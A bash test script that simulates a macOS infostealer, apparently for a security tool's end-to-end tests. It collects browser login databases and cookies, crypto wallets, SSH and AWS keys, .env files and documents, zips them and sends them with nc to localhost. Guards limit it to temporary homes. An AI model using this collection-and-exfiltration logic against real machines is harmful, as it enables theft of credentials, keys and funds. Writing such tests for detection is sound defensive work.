#!/bin/bash
# The same thief as test/e2e/stealer, written as a shell script: Apple's cp,
# ditto and nc do the work, each in a process of its own (#38).
#
# usage: stealer.sh <home> <staging> <steps> <port>
#
# Only for tests. It reads a temporary home, or the one of a throwaway GitHub
# runner, and connects only to this machine.
set -euo pipefail
shopt -s nullglob

home=$(cd "$1" && pwd -P) staging=$2 steps=$3 port=$4
if [ "${GITHUB_ACTIONS:-}" != true ]; then
  case "$home" in
  /private/tmp/?* | /private/var/folders/?*) ;;
  *)
    echo "$home isn't a temporary folder: this script only reads homes made for a test" >&2
    exit 1
    ;;
  esac
fi

step() { : >"$steps/$1"; }
collect() { # collect <kind> <file...>
  local kind=$1 f to
  shift
  for f in "$@"; do
    [ -f "$f" ] || continue
    to="$staging/$kind/${f#"$home"/}"
    mkdir -p "${to%/*}"
    cp "$f" "$to" 2>/dev/null || true # like the real thing, it skips what it can't read
  done
}

mkdir "$staging"
step start
support="$home/Library/Application Support"
collect browsers "$support"/{*,*/*}/{Default,"Profile "*}/{"Login Data",Cookies,"Web Data"}
step browsers
collect wallets "$support"/Exodus/exodus.wallet/* "$home"/.electrum/wallets/*
step wallets
collect keys "$home"/.ssh/* "$home"/.aws/*
step keys
collect env "$home"/{Developer,Projects,code,src,dev,workspace,repos,git,GitHub}/*/.env
step env
collect documents "$home"/{Desktop,Documents}/{*,*/*}
step documents
step zip-start
ditto -c -k --norsrc --noextattr "$staging" "$staging.zip"
step zip-done
nc 127.0.0.1 "$port" <"$staging.zip"
step uploaded
